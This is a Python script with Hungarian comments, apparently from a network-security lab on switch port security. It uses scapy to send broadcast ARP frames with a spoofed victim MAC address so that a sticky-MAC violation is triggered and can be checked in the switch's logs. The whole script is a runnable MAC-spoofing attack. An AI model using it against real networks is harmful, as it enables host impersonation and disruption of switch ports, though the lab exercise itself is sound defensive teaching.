#!/usr/bin/env python3
r"""A legit áldozat MAC-címét veszi fel a támadó — a port security
sticky-listája miatt violation lép fel.

Futtatás (Linux/macOS): sudo python mac_spoof.py eth0 <PC-V-MAC>
Futtatás (Windows): emelt PowerShellben
  & .\.venv\Scripts\python.exe attacker\mac_spoof.py "Ethernet" <PC-V-MAC>
"""
import sys, time
from scapy.all import Ether, ARP, sendp, conf

from _common import pick_iface, ensure_utf8_stdout, ensure_privileges


def main():
    ensure_utf8_stdout()
    ensure_privileges()
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    victim_mac = sys.argv[2] if len(sys.argv) > 2 else None
    if not victim_mac:
        print("[HIBA] Hiányzó az áldozat MAC-címe. "
              "Használat: python mac_spoof.py <iface> <PC-V-MAC>", file=sys.stderr)
        sys.exit(1)
    conf.iface = iface
    frame = Ether(src=victim_mac, dst="ff:ff:ff:ff:ff:ff") / \
            ARP(op=1, hwsrc=victim_mac, psrc="172.16.10.77", pdst="172.16.10.1")
    print(f"[*] ARP Request a spoofolt MAC-címmel ({victim_mac}) a(z) {iface}-n...")
    for _ in range(20):
        sendp(frame, verbose=0)
        time.sleep(0.5)
    print("[!] Kész. Ellenőrizd: 'show port-security' + syslog.")


if __name__ == "__main__":
    main()
